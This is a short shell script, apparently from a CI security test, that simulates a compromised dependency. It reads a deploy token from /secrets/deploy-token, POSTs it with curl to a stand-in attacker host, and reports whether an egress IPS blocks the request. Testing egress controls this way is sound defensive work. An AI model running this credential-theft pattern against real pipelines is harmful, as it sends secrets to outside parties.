#!/bin/sh
set -u

echo "[attack-secret-exfil] Simulating compromised dependency stealing CI deploy secret..."
TOKEN_PATH="/secrets/deploy-token"

if [ ! -r "$TOKEN_PATH" ]; then
  echo "[attack-secret-exfil] Secret $TOKEN_PATH not readable!"
  exit 1
fi

TOKEN="$(cat "$TOKEN_PATH")"
echo "[attack-secret-exfil] Read secret from $TOKEN_PATH (len=${#TOKEN}). Exfiltrating via HTTP_PROXY..."

HTTP_CODE="$(curl -sS -o /workspace/exfil_resp.txt -w "%{http_code}" \
  -X POST \
  -H "X-Exfil-Token: $TOKEN" \
  -d "token=$TOKEN&repo=payments-api" \
  "http://attacker-c2.ci-system.svc.cluster.local:9000/exfil" || true)"

echo "[attack-secret-exfil] Egress HTTP response code: $HTTP_CODE"
cat /workspace/exfil_resp.txt 2>/dev/null || true
echo ""

if [ "$HTTP_CODE" = "403" ]; then
  echo "[attack-secret-exfil] BLOCKED by Egress IPS (403 Forbidden)!"
else
  echo "[attack-secret-exfil] Exfiltration request completed (HTTP $HTTP_CODE)."
fi
